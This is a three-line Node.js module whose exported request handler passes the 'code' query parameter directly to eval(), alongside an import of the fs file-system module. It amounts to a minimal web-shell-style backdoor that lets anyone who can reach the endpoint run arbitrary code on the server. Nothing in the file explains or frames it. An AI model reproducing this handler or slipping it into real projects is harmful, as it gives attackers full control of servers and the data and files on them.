const fs=require('fs');
function h(req,res){ eval(req.query.code); }
module.exports=h;
